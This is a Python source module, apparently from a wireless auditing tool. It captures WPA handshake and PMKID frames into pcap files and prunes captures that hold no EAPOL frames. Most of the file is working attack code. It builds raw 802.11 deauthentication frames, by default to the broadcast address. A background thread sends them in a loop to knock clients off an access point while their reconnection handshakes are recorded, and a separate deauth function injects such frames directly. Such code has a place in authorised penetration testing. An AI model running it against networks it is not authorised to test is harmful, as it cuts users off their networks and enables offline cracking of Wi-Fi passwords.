from __future__ import annotations

import struct
import threading
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from typing import BinaryIO

from .models import InjectionResult
from .paths import resolve_outdir
from .radio import Capability
from .scan import MAX_EAPOL_FRAMES, _sniff_frames, is_eapol_frame

PCAP_MAGIC = 0xA1B2C3D4
LINKTYPE_IEEE802_11 = 105
PCAP_HEADER_SIZE = 24
CAPTURE_PREFIXES = ("handshake-", "pmkid-")


class InjectionUnsupportedError(RuntimeError):
    """The selected adapter cannot inject frames."""


def _pcap_write(path: Path, frames: list[bytes]) -> None:
    with path.open("wb") as handle:
        handle.write(
            struct.pack("<IHHIIII", PCAP_MAGIC, 2, 4, 0, 0, 65535, LINKTYPE_IEEE802_11)
        )
        for raw in frames:
            now = time.time()
            seconds = int(now)
            microseconds = int((now - seconds) * 1_000_000)
            handle.write(struct.pack("<IIII", seconds, microseconds, len(raw), len(raw)))
            handle.write(raw)


def _pcap_frames(data: bytes):
    if len(data) < PCAP_HEADER_SIZE or struct.unpack_from("<I", data, 0)[0] != PCAP_MAGIC:
        return
    offset = PCAP_HEADER_SIZE
    while offset + 16 <= len(data):
        _, _, included, _ = struct.unpack_from("<IIII", data, offset)
        offset += 16
        if included <= 0 or offset + included > len(data):
            return
        yield data[offset : offset + included]
        offset += included


def pcap_has_eapol(data: bytes) -> bool:
    return any(is_eapol_frame(frame) for frame in _pcap_frames(data))


def _stream_frames(handle: BinaryIO) -> Iterator[bytes]:
    """Yield pcap frames from a file handle one record at a time."""
    header = handle.read(PCAP_HEADER_SIZE)
    if len(header) < PCAP_HEADER_SIZE or struct.unpack_from("<I", header, 0)[0] != PCAP_MAGIC:
        return
    while True:
        record = handle.read(16)
        if len(record) < 16:
            return
        _, _, included, _ = struct.unpack_from("<IIII", record, 0)
        if included <= 0:
            return
        frame = handle.read(included)
        if len(frame) < included:
            return
        yield frame


def pcap_has_eapol_stream(handle) -> bool:
    return any(is_eapol_frame(frame) for frame in _stream_frames(handle))


def verify_capture(path: Path | str) -> bool:
    with Path(path).open("rb") as handle:
        return pcap_has_eapol_stream(handle)


def prune_empty_captures(directory: Path | str | None = None) -> int:
    """Remove handshake/PMKID pcaps with no usable EAPOL frames."""
    root = Path(directory) if directory is not None else resolve_outdir()
    removed = 0
    if not root.is_dir():
        return removed
    for path in root.glob("*.pcap"):
        if not path.name.startswith(CAPTURE_PREFIXES):
            continue
        try:
            with path.open("rb") as handle:
                if not pcap_has_eapol_stream(handle):
                    path.unlink()
                    removed += 1
        except OSError:
            continue
    return removed


def _capture_eapol(
    cap: Capability,
    duration: float,
    prefix: str,
    bssid: str | None = None,
    client: str | None = None,
    count: int = 3,
    sniff: Callable[[str, Callable[[bytes], None], float], None] | None = None,
    send: Callable[[str, bytes], None] | None = None,
    outdir: Path | None = None,
) -> Path | None:
    frames: list[bytes] = []
    full = threading.Event()
    sniff = _sniff_frames if sniff is None else sniff
    send = _send_frame if send is None else send

    def on_frame(raw: bytes) -> None:
        if len(frames) < MAX_EAPOL_FRAMES and is_eapol_frame(raw):
            frames.append(raw)
            if len(frames) >= MAX_EAPOL_FRAMES:
                full.set()

    stop = threading.Event()
    trigger: threading.Thread | None = None
    if bssid is not None:
        if not cap.can_inject:
            raise InjectionUnsupportedError(f"{cap.iface} cannot inject frames")
        frame = build_deauth(bssid, client or "ff:ff:ff:ff:ff:ff")
        announced = threading.Event()

        def force() -> None:
            for _ in range(count):
                try:
                    send(cap.iface, frame)
                except OSError:
                    pass
            announced.set()
            while not stop.wait(1.0):
                try:
                    send(cap.iface, frame)
                except OSError:
                    pass

        trigger = threading.Thread(target=force, daemon=True)
        trigger.start()
        announced.wait(timeout=2.0)

    try:
        sniff(cap.iface, on_frame, duration, stop=full.is_set)
    finally:
        stop.set()
        if trigger is not None:
            trigger.join(timeout=2.0)

    if not frames:
        return None
    root = outdir if outdir is not None else resolve_outdir()
    path = root / f"{prefix}-{cap.iface}-{int(time.time())}.pcap"
    _pcap_write(path, frames)
    return path


def capture_handshake(
    cap: Capability,
    duration: float,
    bssid: str | None = None,
    client: str | None = None,
    count: int = 3,
    sniff: Callable[[str, Callable[[bytes], None], float], None] | None = None,
    send: Callable[[str, bytes], None] | None = None,
    outdir: Path | None = None,
) -> Path | None:
    return _capture_eapol(
        cap, duration, "handshake", bssid, client, count, sniff, send, outdir
    )


def capture_pmkid(
    cap: Capability,
    duration: float,
    bssid: str | None = None,
    client: str | None = None,
    count: int = 3,
    sniff: Callable[[str, Callable[[bytes], None], float], None] | None = None,
    send: Callable[[str, bytes], None] | None = None,
    outdir: Path | None = None,
) -> Path | None:
    return _capture_eapol(
        cap, duration, "pmkid", bssid, client, count, sniff, send, outdir
    )


_HEX_DIGITS = frozenset("0123456789abcdefABCDEF")


def parse_mac(value: str) -> str:
    """Normalize a MAC address to 12 hex digits, rejecting malformed input."""
    cleaned = value.replace(":", "").replace("-", "")
    if len(cleaned) != 12 or not all(char in _HEX_DIGITS for char in cleaned):
        raise ValueError(f"invalid MAC address: {value!r}")
    return cleaned


def build_deauth(bssid: str, client: str) -> bytes:
    bssid_bytes = bytes.fromhex(parse_mac(bssid))
    client_bytes = bytes.fromhex(parse_mac(client))
    reason_disassoc_inactivity = b"\x03\x00"
    return (
        b"\xc0\x00\x00\x00"
        + client_bytes
        + bssid_bytes
        + bssid_bytes
        + b"\x00\x00"
        + reason_disassoc_inactivity
    )


def _send_frame(iface: str, frame: bytes) -> None:
    from .rawsock import send_frame

    send_frame(iface, frame)


def deauth(cap: Capability, bssid: str, client: str, count: int = 1) -> InjectionResult:
    if not cap.can_inject:
        raise InjectionUnsupportedError(f"{cap.iface} cannot inject frames")
    frame = build_deauth(bssid, client)
    for _ in range(count):
        _send_frame(cap.iface, frame)
    return InjectionResult(sent=count)
